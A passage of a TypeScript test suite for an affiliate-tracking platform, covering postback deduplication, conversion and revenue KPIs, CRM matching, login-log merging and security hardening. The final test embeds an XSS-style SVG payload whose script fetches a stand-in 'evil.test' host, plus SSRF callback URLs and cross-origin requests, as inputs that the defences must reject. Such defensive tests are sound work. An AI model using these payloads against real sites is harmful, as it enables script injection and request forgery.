  const dupPay = await processTrackingPostbackIngestion(
    {
      protocol: 'GET',
      mode: 'production',
      clickId: 'amal@ptsbi__1',
      subId: 'partner.ref@ybl',
      offerId: 'OFR-HYBRID-1',
      event: 'Account_Activated',
      txnId: 'TXN-HYBRID-PAY-1-DUP',
      ip: '45.64.222.10',
    },
    store
  );
  assert.equal(dupPay.ok, false);
  assert.equal(dupPay.statusCode, 409);

  // 8. Final Dashboard KPIs: Total Leads = 1, Total Conversions = 3 (1 Install + 2 Activations), Total Revenue = ₹600 (strictly 2 x ₹300 payable)
  const kpisFinal = calculateDashboardKPIs(
    store.campaigns,
    store.settings.exchangeRates,
    {
      submissions: store.submissions,
      conversions: store.conversions,
    }
  );
  assert.equal(kpisFinal.totalLeads, 1);
  assert.equal(kpisFinal.totalConversions, 3);
  assert.equal(kpisFinal.totalRevenue, 600);

  // 9. TrackerX lookup by plain base UPI ('Amal@ptsbi') cleanly resolves suffixed submissions/conversions
  const trackerResult = evaluateUniversalCampaignTracker(
    {
      campaignIdOrOfferId: 'CMP-HYBRID-1',
      rawUpiId: 'Amal@ptsbi',
    },
    {
      campaigns: store.campaigns,
      submissions: store.submissions,
      conversions: store.conversions,
      payments: store.payments,
    }
  );
  assert.equal(trackerResult.ok, true);
  assert.equal(
    trackerResult.currentEventStatus,
    'Conversion Tracked · Payment Eligible'
  );
  assert.equal(trackerResult.applicablePayoutInr, 120);

  // 10. Offline CRM matching handles suffixed click_id (amal@ptsbi__3) and uses campaign's ₹300 revenue
  const sub3 = await processTrackingSubmissionIntake(
    {
      campaignId: 'CMP-HYBRID-1',
      userName: 'Amal',
      upiId: 'Amal@ptsbi',
      subId: 'REF-PARTNER-9',
      referralId: 'REF-PARTNER-9',
      ipAddress: '106.51.72.201',
      userAgent: 'CrosX-Test/2.0',
    },
    store
  );
  assert.equal(sub3.clickId, 'amal@ptsbi__3');

  const crmMatch = matchCrmRowsAgainstReports(
    [
      {
        rowNumber: 2,
        upiOrClickId: 'amal@ptsbi__3',
        submissionId: '',
        subId: 'partner.ref@ybl',
        mobile: '',
        email: '',
        fullName: 'Amal',
        campaignHint: 'Upstox Hybrid Offer',
        event: 'Account_Activated',
        payout: 7777, // should be ignored in favor of Campaign's ₹300 advertiser payout
        status: 'approved',
        txnId: 'TXN-CRM-HYBRID-3',
        timestamp: '2026-12-15T12:00:00Z',
        rawRecord: { click_id: 'amal@ptsbi__3', campaign: 'Upstox Hybrid Offer' },
      },
    ],
    {
      campaigns: store.campaigns,
      submissions: store.submissions,
      conversions: store.conversions,
      referrals: store.referrals,
    }
  );
  assert.equal(crmMatch.readyToConvertCount, 1);
  assert.equal(crmMatch.rows[0].submissionId, sub3.submission?.id);
  assert.equal(crmMatch.rows[0].userUpiId, 'amal@ptsbi');
  assert.equal(crmMatch.rows[0].advertiserRevenueInr, 300);
});

test('All-Event Conversion Counting: Install + Register + Account Open + Trade = 4 Total Conversions while Revenue stays Payable-Only and Total Leads stays Lead-Event-Only', async () => {
  const {
    createEmptyBackendStore,
    applyBackendStoreAction,
    processTrackingSubmissionIntake,
    processTrackingPostbackIngestion,
  } = await import('./backend-tracking-engine.ts');
  const {
    DEFAULT_ADVANCED_OPTIONS,
    calculateDashboardKPIs,
    buildMonthlySubmissionConversionSeries,
  } = await import('./crosx-logic.ts');

  const store = createEmptyBackendStore();
  await applyBackendStoreAction(
    'add_campaign',
    {
      id: 'CMP-FOUR-EVT',
      offerId: 'OFR-FOUR-EVT',
      name: 'AngelOne 4-Step Funnel',
      brand: 'AngelOne',
      category: 'Demat',
      description: 'Install, Register, Account Open, and First Trade',
      status: 'active',
      startDate: '2026-01-01',
      endDate: '2026-12-31',
      totalCap: 5000,
      unlimitedCap: false,
      logoAsset: null,
      trackingMethod: 'S2S',
      trackingUrl: 'https://advertiser.example/click?oid=404&c={c}&x={x}',
      clickTrackingEnabled: true,
      conversionTrackingEnabled: true,
      attributionWindowDays: 30,
      attributionModel: 'last_touch',
      conversionEvents: [
        { id: 'e1', name: 'Install', identifier: 'Install', description: 'App install', active: true, payoutMappingInr: 0 },
        { id: 'e2', name: 'Register', identifier: 'Register', description: 'User registered', active: true, payoutMappingInr: 0 },
        { id: 'e3', name: 'Account Open', identifier: 'Account_Open', description: 'Demat opened', active: true, payoutMappingInr: 0 },
        { id: 'e4', name: 'Trade', identifier: 'Trade', description: 'First trade completed', active: true, payoutMappingInr: 200 },
      ],
      eventAlerts: [],
      templateId: 'TPL-404',
      payoutType: 'CPA',
      advertiserPayout: 500,
      payoutAmount: 200,
      referralPayout: 50,
      currency: 'INR',
      exchangeRateToInr: 1,
      payableEventId: 'Trade',
      leadEventId: 'Register',
      conversionCondition: 'Trade',
      dailyCap: 500,
      advancedOptions: {
        ...DEFAULT_ADVANCED_OPTIONS,
        referralFeaturesEnabled: true,
        referralLinkedEventId: 'Trade',
      },
      clicks: 0,
      conversions: 0,
      revenue: 0,
      payoutTotal: 0,
      createdAt: '2026-12-15',
    },
    store
  );

  const sub = await processTrackingSubmissionIntake(
    {
      campaignId: 'CMP-FOUR-EVT',
      userName: 'Rohan',
      upiId: 'rohan@ptsbi',
      subId: 'direct',
      ipAddress: '103.21.58.77',
      userAgent: 'CrosX-Test/2.0',
    },
    store
  );
  assert.equal(sub.ok, true);
  const clickId = sub.clickId || undefined;

  const events = ['Install', 'Register', 'Account_Open', 'Trade'] as const;
  for (let i = 0; i < events.length; i++) {
    const res = await processTrackingPostbackIngestion(
      {
        protocol: 'GET',
        mode: 'production',
        clickId,
        offerId: 'OFR-FOUR-EVT',
        event: events[i],
        txnId: `TXN-FOUR-${i + 1}`,
        ip: '45.64.222.15',
      },
      store
    );
    assert.equal(res.ok, true);
    assert.equal(res.statusCode, 200);
  }

  // All 4 events received => Total Conversions = 4 (1 event = 1 conversion!)
  // Lead Event = Register => Total Leads = 1
  // Payable Event = Trade => Total Revenue = ₹500, Total Payout = ₹200
  const kpis = calculateDashboardKPIs(store.campaigns, store.settings.exchangeRates, {
    submissions: store.submissions,
    conversions: store.conversions,
  });
  assert.equal(kpis.totalConversions, 4);
  assert.equal(kpis.totalLeads, 1);
  assert.equal(kpis.totalRevenue, 500);
  assert.equal(kpis.totalPayout, 200);
  assert.equal(store.campaigns[0].conversions, 4);
  assert.equal(store.campaigns[0].revenue, 500);

  // Overview monthly chart also counts all 4 events so chart matches Total Conversion card 1:1
  const series = buildMonthlySubmissionConversionSeries(
    store.submissions,
    store.conversions,
    'Monthly',
    new Date(),
    store.campaigns
  );
  const chartConvTotal = series.reduce((sum, pt) => sum + pt.conversions, 0);
  assert.equal(chartConvTotal, 4);
});

test('mergeAuthActivityLogs deduplicates server + local login attempts and server telemetry persists & clears cleanly', async () => {
  const { mergeAuthActivityLogs } = await import('./auth-rbac.ts');
  const {
    recordAuthLoginAttemptInRedis,
    listAuthLoginAttemptsFromRedis,
    clearAuthTelemetryInRedis,
    getAuthLogsClearedAtFromRedis,
  } = await import('./session-server.ts');

  const now = new Date('2026-12-15T18:00:00.000Z').toISOString();
  const plus2s = new Date('2026-12-15T18:00:02.000Z').toISOString();
  const earlier = new Date('2026-12-15T17:45:00.000Z').toISOString();

  const serverAttempt = {
    id: '550e8400-e29b-41d4-a716-446655440000',
    email: 'amal@crosx.in',
    actorName: 'Amal (Super Administrator)',
    status: 'success' as const,
    authMethod: 'password_vault' as const,
    deviceIdentifier: 'Android 14 · Chrome 131 · DEV-CX-4411',
    deviceType: 'Mobile' as const,
    ipAddress: '103.42.88.19',
    location: 'CrosX Verified',
    failureReason: null,
    timestamp: now,
  };

  const duplicateClientPlaceholder = {
    id: 'AUTH-9912',
    email: 'amal@crosx.in',
    actorName: 'Amal (Super Administrator)',
    status: 'success' as const,
    authMethod: 'password_vault' as const,
    deviceIdentifier: 'Android 14 · Chrome 131 · DEV-CX-4411',
    deviceType: 'Mobile' as const,
    ipAddress: 'CrosX Edge',
    location: 'crosmo.crosx.in',
    failureReason: null,
    timestamp: plus2s,
  };

  const failedAttempt = {
    id: '550e8400-e29b-41d4-a716-446655440001',
    email: 'amal@crosx.in',
    actorName: 'amal (Unverified)',
    status: 'failed' as const,
    authMethod: 'password_vault' as const,
    deviceIdentifier: 'Windows 11 · Chrome 131 · DEV-CX-8201',
    deviceType: 'Desktop' as const,
    ipAddress: '103.42.88.19',
    location: 'CrosX Edge',
    failureReason: 'Invalid login credentials',
    timestamp: earlier,
  };

  // Client placeholder + server attempt within 15s collapse into 1 entry preferring real server IP
  const merged = mergeAuthActivityLogs(
    [duplicateClientPlaceholder],
    [serverAttempt, failedAttempt],
    20
  );
  assert.equal(merged.length, 2);
  assert.equal(merged[0].ipAddress, '103.42.88.19');
  assert.equal(merged[0].status, 'success');
  assert.equal(merged[1].status, 'failed');

  // Empty server array merged with local attempts preserves local attempts instead of wiping them
  const preservedLocal = mergeAuthActivityLogs([], [serverAttempt], 20);
  assert.equal(preservedLocal.length, 1);
  assert.equal(preservedLocal[0].id, serverAttempt.id);

  // Server ring-buffer + Redis persistence records & returns attempts, and clearAuthTelemetryInRedis empties them
  await clearAuthTelemetryInRedis();
  await recordAuthLoginAttemptInRedis(failedAttempt);
  await recordAuthLoginAttemptInRedis(serverAttempt);

  const stored = await listAuthLoginAttemptsFromRedis(10);
  assert.equal(stored.length, 2);
  assert.equal(stored[0].id, serverAttempt.id);
  assert.equal(stored[1].id, failedAttempt.id);

  const clearedCount = await clearAuthTelemetryInRedis();
  assert.ok(clearedCount >= 2);
  const afterClear = await listAuthLoginAttemptsFromRedis(10);
  assert.equal(afterClear.length, 0);
  const clearedAt = await getAuthLogsClearedAtFromRedis();
  assert.ok(typeof clearedAt === 'string' && clearedAt.length > 0);
});

test('DSA optimizations preserve exact results across revenue summary, scatter series, facet filtering, and large timestamp datasets', async () => {
  const {
    calculateRevenueSummaryMetrics,
    buildMonthlyCategoryRevenueScatter,
    buildMonthlySubmissionConversionSeries,
    filterRecordsByQueryAndFacets,
    DEFAULT_EXCHANGE_RATES_TO_INR,
    DEFAULT_ADVANCED_OPTIONS,
  } = await import('./crosx-logic.ts');

  const baseCampaigns = [
    {
      id: 'CMP-DSA-1',
      offerId: 'OFR-DSA-1',
      name: 'Fintech Alpha',
      brand: 'Alpha',
      category: 'Fintech',
      description: 'Alpha',
      status: 'active' as const,
      startDate: '2026-01-01',
      endDate: '2026-12-31',
      totalCap: 1000,
      unlimitedCap: false,
      trackingMethod: 'S2S' as const,
      trackingUrl: 'https://example.com',
      clickTrackingEnabled: true,
      conversionTrackingEnabled: true,
      attributionWindowDays: 30,
      attributionModel: 'last_touch' as const,
      conversionEvents: [],
      eventAlerts: [],
      templateId: 'TPL-1',
      payoutType: 'CPA' as const,
      advertiserPayout: 1000,
      payoutAmount: 400,
      referralPayout: 100,
      currency: 'INR' as const,
      exchangeRateToInr: 1,
      payableEventId: 'trade',
      conversionCondition: 'Trade',
      dailyCap: 1000,
      advancedOptions: { ...DEFAULT_ADVANCED_OPTIONS },
      clicks: 10,
      conversions: 0,
      revenue: 0,
      payoutTotal: 0,
      createdAt: '2026-01-01',
    },
    {
      id: 'CMP-DSA-2',
      offerId: 'OFR-DSA-2',
      name: 'Credit Beta',
      brand: 'Beta',
      category: 'Credit Cards',
      description: 'Beta',
      status: 'active' as const,
      startDate: '2026-01-01',
      endDate: '2026-12-31',
      totalCap: 1000,
      unlimitedCap: false,
      trackingMethod: 'S2S' as const,
      trackingUrl: 'https://example.com',
      clickTrackingEnabled: true,
      conversionTrackingEnabled: true,
      attributionWindowDays: 30,
      attributionModel: 'last_touch' as const,
      conversionEvents: [],
      eventAlerts: [],
      templateId: 'TPL-1',
      payoutType: 'CPA' as const,
      advertiserPayout: 10,
      payoutAmount: 4,
      referralPayout: 1,
      currency: 'USD' as const,
      exchangeRateToInr: 85,
      payableEventId: 'approved',
      conversionCondition: 'Approved',
      dailyCap: 1000,
      advancedOptions: { ...DEFAULT_ADVANCED_OPTIONS },
      clicks: 10,
      conversions: 0,
      revenue: 0,
      payoutTotal: 0,
      createdAt: '2026-01-01',
    },
  ];

  const convs = [
    {
      id: 'CV-1',
      conversionId: 'CV-1',
      clickId: 'c1',
      campaignId: 'CMP-DSA-1',
      offerId: 'OFR-DSA-1',
      campaignName: 'Fintech Alpha',
      source: 's',
      subId: 'sub',
      eventType: 'install',
      isPayableEvent: false,
      payout: 0,
      revenue: 0,
      status: 'approved' as const,
      trackingStatus: 'delivered' as const,
      ipAddress: '1.1.1.1',
      timestamp: '2026-03-10T10:00:00.000Z',
    },
    {
      id: 'CV-2',
      conversionId: 'CV-2',
      clickId: 'c2',
      campaignId: 'CMP-DSA-1',
      offerId: 'OFR-DSA-1',
      campaignName: 'Fintech Alpha',
      source: 's',
      subId: 'sub',
      eventType: 'trade',
      isPayableEvent: true,
      payout: 400,
      revenue: 1000,
      status: 'approved' as const,
      trackingStatus: 'delivered' as const,
      ipAddress: '1.1.1.2',
      timestamp: '2026-03-12T10:00:00.000Z',
    },
    {
      id: 'CV-3',
      conversionId: 'CV-3',
      clickId: 'c3',
      campaignId: 'CMP-DSA-2',
      offerId: 'OFR-DSA-2',
      campaignName: 'Credit Beta',
      source: 's',
      subId: 'sub',
      eventType: 'approved',
      isPayableEvent: true,
      payout: 4,
      revenue: 10,
      sourceCurrency: 'USD' as const,
      exchangeRateToInr: 85,
      status: 'approved' as const,
      trackingStatus: 'delivered' as const,
      ipAddress: '1.1.1.3',
      timestamp: '2026-03-15T10:00:00.000Z',
    },
    {
      id: 'CV-4',
      conversionId: 'CV-4',
      clickId: 'c4',
      campaignId: 'CMP-DSA-1',
      offerId: 'OFR-DSA-1',
      campaignName: 'Fintech Alpha',
      source: 's',
      subId: 'sub',
      eventType: 'trade',
      isPayableEvent: true,
      payout: 400,
      revenue: 1000,
      status: 'chargeback' as const,
      trackingStatus: 'delivered' as const,
      ipAddress: '1.1.1.4',
      timestamp: '2026-03-16T10:00:00.000Z',
    },
  ];

  // 1. Single-pass scatter series includes both revenueInr and per-month/total conversions (including non-payable milestones, excluding chargeback)
  const scatter = buildMonthlyCategoryRevenueScatter(
    baseCampaigns,
    convs,
    DEFAULT_EXCHANGE_RATES_TO_INR
  );
  const fintechSeries = scatter.find((s) => s.category === 'Fintech');
  const creditSeries = scatter.find((s) => s.category === 'Credit Cards');
  assert.ok(fintechSeries && creditSeries);
  assert.equal(fintechSeries.totalRevenueInr, 1000);
  assert.equal(fintechSeries.totalConversions, 2); // install + trade (excludes chargeback)
  assert.equal(fintechSeries.points[2].conversions, 2); // March (index 2)
  assert.equal(creditSeries.totalRevenueInr, 850); // $10 * 85
  assert.equal(creditSeries.totalConversions, 1);

  // 2. Single-pass O(C + B + P) revenue summary matches expected totals & per-campaign breakdowns
  const revSummary = calculateRevenueSummaryMetrics(
    [
      {
        id: 'BIL-1',
        invoiceNumber: 'INV-1',
        advertiserName: 'Alpha',
        campaignId: 'CMP-DSA-1',
        offerId: 'OFR-DSA-1',
        campaignName: 'Fintech Alpha',
        sourceAmount: 1000,
        sourceCurrency: 'INR',
        exchangeRateToInr: 1,
        amountInr: 1000,
        status: 'Received',
        paymentMethod: 'NEFT',
        gatewayReference: 'REF-1',
        idempotencyKey: 'IDEMP-1',
        billingPeriod: 'Mar 2026',
        transactionDate: '2026-03-20T00:00:00.000Z',
      },
      {
        id: 'BIL-2',
        invoiceNumber: 'INV-2',
        advertiserName: 'Beta',
        campaignId: 'CMP-DSA-2',
        offerId: 'OFR-DSA-2',
        campaignName: 'Credit Beta',
        sourceAmount: 10,
        sourceCurrency: 'USD',
        exchangeRateToInr: 85,
        amountInr: 850,
        status: 'Unpaid Invoice',
        paymentMethod: 'Wire',
        gatewayReference: 'REF-2',
        idempotencyKey: 'IDEMP-2',
        billingPeriod: 'Mar 2026',
        transactionDate: '2026-03-21T00:00:00.000Z',
      },
    ],
    [
      {
        id: 'PAY-1',
        recipientName: 'User 1',
        recipientIdentifier: 'u1@okaxis',
        recipientType: 'User',
        campaignId: 'CMP-DSA-1',
        offerId: 'OFR-DSA-1',
        campaignName: 'Fintech Alpha',
        advertiserName: 'Alpha',
        relatedConversionId: 'CV-2',
        paymentMethod: 'UPI',
        sourceAmount: 400,
        sourceCurrency: 'INR',
        exchangeRateToInr: 1,
        amountInr: 400,
        status: 'Paid',
        executionMode: 'live_reconciled',
        gatewayReference: 'UTR-1',
        idempotencyKey: 'PAY-IDEMP-1',
        createdDate: '2026-03-20T00:00:00.000Z',
        paidDate: '2026-03-20T00:05:00.000Z',
        auditTrail: [],
      },
    ],
    baseCampaigns
  );
  assert.equal(revSummary.totalBillingsReceivedInr, 1000);
  assert.equal(revSummary.unpaidInvoicesInr, 850);
  assert.equal(revSummary.totalPaymentsMadeInr, 400);
  assert.equal(revSummary.outstandingBalanceInr, 600);
  assert.equal(revSummary.campaignBreakdown.length, 2);
  assert.equal(revSummary.campaignBreakdown[0].campaignId, 'CMP-DSA-1');
  assert.equal(revSummary.campaignBreakdown[0].outstandingBalanceInr, 600);
  assert.equal(revSummary.campaignBreakdown[0].netMarginInr, 600);

  // 3. Monthly submission/conversion series handles 10,000+ timestamps without Math.max stack overflow
  const bulkSubs = Array.from({ length: 12000 }, (_, i) => ({
    id: `SUB-${i}`,
    timestamp: '2026-04-01T00:00:00.000Z',
  }));
  const monthlySeries = buildMonthlySubmissionConversionSeries(bulkSubs, convs);
  assert.equal(monthlySeries.length, 12);
  assert.equal(monthlySeries[3].submissions, 12000); // April

  // 4. Hoisted facet + date-window filtering returns exact subset
  const nowIso = new Date().toISOString();
  const oldIso = '2020-01-01T00:00:00.000Z';
  const filtered = filterRecordsByQueryAndFacets(
    [
      { id: '1', name: 'Upstox Alpha', status: 'active', createdAt: nowIso },
      { id: '2', name: 'Upstox Old', status: 'active', createdAt: oldIso },
      { id: '3', name: 'Upstox Paused', status: 'paused', createdAt: nowIso },
    ],
    {
      searchQuery: 'upstox',
      searchKeys: ['name'],
      facets: { status: 'active' },
      dateKey: 'createdAt',
      datePreset: '7d',
    }
  );
  assert.deepEqual(
    filtered.map((r) => r.id),
    ['1']
  );
});

test('security hardening: cxdl2 stealth deep-link encryption uses unique CSPRNG nonces and rejects tampering', async () => {
  const { encodeStealthDeepLinkPayload, decodeStealthDeepLinkPayload } =
    await import('./crosx-logic.ts');

  const destUrl = 'https://advertiser.in/offer?click_id=user%40okicici&sub1=r9988abc';
  const tokenA = encodeStealthDeepLinkPayload(destUrl, 'r9988abc');
  const tokenB = encodeStealthDeepLinkPayload(destUrl, 'r9988abc');
  assert.equal(tokenA.startsWith('cxdl2_'), true);
  assert.equal(tokenB.startsWith('cxdl2_'), true);
  assert.notEqual(tokenA, tokenB);

  const decoded = decodeStealthDeepLinkPayload(tokenA, 'r9988abc');
  assert.equal(decoded, destUrl);

  assert.equal(decodeStealthDeepLinkPayload(tokenA, 'other123'), null);
  const parts = tokenA.split('_');
  const tamperedCipher =
    parts[2].slice(0, -1) + (parts[2].endsWith('a') ? 'b' : 'a');
  assert.equal(
    decodeStealthDeepLinkPayload(
      `${parts[0]}_${parts[1]}_${tamperedCipher}_${parts[3]}`,
      'r9988abc'
    ),
    null
  );
});

test('security hardening: scrypt bounds, SVG data-URI script blocking, SSRF CIDR blocking, and CSRF checks', async () => {
  const {
    hashAdminPasswordScrypt,
    verifyAdminPasswordScrypt,
    inspectPayloadForMaliciousPatterns,
    enforceUpstashDistributedRateLimit,
  } = await import('./security-shield.ts');
  const { validateProfileAvatarUpload } = await import('./auth-rbac.ts');
  const { isSameOriginMutationRequest } = await import('./edge-security.ts');
  const { validateSafeOutboundCallbackUrl } = await import(
    './backend-tracking-engine.ts'
  );

  const validHash = hashAdminPasswordScrypt('StrongPass#2026!');
  assert.equal(verifyAdminPasswordScrypt('StrongPass#2026!', validHash), true);
  assert.equal(verifyAdminPasswordScrypt('WrongPass#2026!', validHash), false);
  const digestPart = validHash.split('$').pop() || '';
  assert.equal(
    verifyAdminPasswordScrypt('StrongPass#2026!', `scrypt$99999999$8$1$short$${digestPart}`),
    false
  );
  assert.equal(
    verifyAdminPasswordScrypt('StrongPass#2026!', `scrypt$16384$8$1$tiny$${digestPart}`),
    false
  );

  const maliciousSvg =
    'data:image/svg+xml;base64,' +
    Buffer.from('<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"><script>fetch("https://evil.test")</script></svg>').toString('base64');
  assert.equal(
    inspectPayloadForMaliciousPatterns({ avatarUrl: maliciousSvg }, 'body').safe,
    false
  );
  assert.equal(
    validateProfileAvatarUpload({ dataUrl: maliciousSvg }).valid,
    false
  );

  const validPng =
    'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==';
  assert.equal(
    inspectPayloadForMaliciousPatterns({ avatarUrl: validPng }, 'body').safe,
    true
  );
  assert.equal(validateProfileAvatarUpload({ dataUrl: validPng }).valid, true);

  assert.equal(
    isSameOriginMutationRequest({
      origin: 'https://evil-attacker.example',
      host: 'crosmo.crosx.in',
      requestedWith: 'XMLHttpRequest',
    }),
    false
  );
  assert.equal(
    isSameOriginMutationRequest({
      origin: 'https://crosmo.crosx.in',
      host: 'crosmo.crosx.in',
    }),
    true
  );

  assert.equal(
    validateSafeOutboundCallbackUrl('http://198.18.0.1/callback').valid,
    false
  );
  assert.equal(
    validateSafeOutboundCallbackUrl('http://[::ffff:100.64.0.5]/internal').valid,
    false
  );
  assert.equal(
    validateSafeOutboundCallbackUrl('https://callbacks.partner-network.example/pb').valid,
    true
  );

  let lastAllowed = true;
  for (let i = 0; i < 40; i += 1) {
    const res = await enforceUpstashDistributedRateLimit('198.51.100.77', 'login_bruteforce');
    lastAllowed = res.allowed;
    if (!lastAllowed) break;
  }
  assert.equal(lastAllowed, false);
});






